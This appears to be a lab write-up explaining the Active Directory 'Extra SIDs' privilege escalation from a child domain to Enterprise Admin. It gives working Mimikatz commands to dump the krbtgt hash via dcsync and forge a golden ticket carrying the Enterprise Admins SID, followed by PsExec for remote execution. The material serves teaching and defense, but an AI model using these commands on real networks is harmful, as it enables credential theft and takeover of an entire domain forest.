# Extra SIDs

Even you have compromised the account who is part of Domain Admin, but ultimate goal is to get Enterprise Admin

* Extra SIDs
  * Fields inside the TGT or TGS
    * TGT is created by DC and encrypted by krbtgt password hash
  * We craft a golden ticket, we create a TGT with our desired group membership
    * The ExtraSids field within the KERB\_VALIDATION\_INFO structure includes SIDs
* Domain trust
  * Depends on the trust key
  * A shared secret, created when the trust is configured
  * Once established, a new computer account with the name of the trusted domain is also created
* Bi-directional trust
  * Both domain create the trust accounts and both accounts have the same password hash

## Attack Flow

We don't actually need the trust key

Assume that we compromise the krbtgt password hash, we can craft a golden ticket that contains an ExtraSids with group membership of Enterprise Admin

```powershell
# Use mimikatz to get krbtgt NTLM hash
mimikatz # lsadump::dcsync /domain:child.xdrlab.local /user:CHILD\krbtgt

# As part of the kerberos::golden command’s arguments
# We will need the domain SID for both domains
PS C:\> Get-DomainSID -Domain child.xdrlab.local
PS C:\> Get-DomainSID -Domain xdrlab.local

# We need the RID of the Enterprise Admins group
# Luckily, this is a static value of 519 
# This means we can append the value “519” to the domain SID to obtain the SID of the Enterprise Admins group
# /user: we can fake whatever use for it
# /sid: the origin domain SID
# /sids: Enterprise Admin SID
mimikatz # kerberos::golden /user:fakeuser /domain:child.xdrlab.local /sid:S-1-5-21-3776646582-2086779273-4091361643 /krbtgt:4b6af2bf64714682eeef64f516a08949 /sids:S-1-5-21-1095350385-1831131555-2412080359-519 /ptt

Golden ticket for 'fakeuser @ child.xdrlab.local' successfully submitted for current session
```

Once the golden ticket has been injected into the current session, we exit the mimikatz and use PsExec to do the remote host code execution

```powershell
PS C:\> C:\Users\jieliau\Downloads\SysinternalsSuite\PsExec.exe \\winad2019 cmd
```
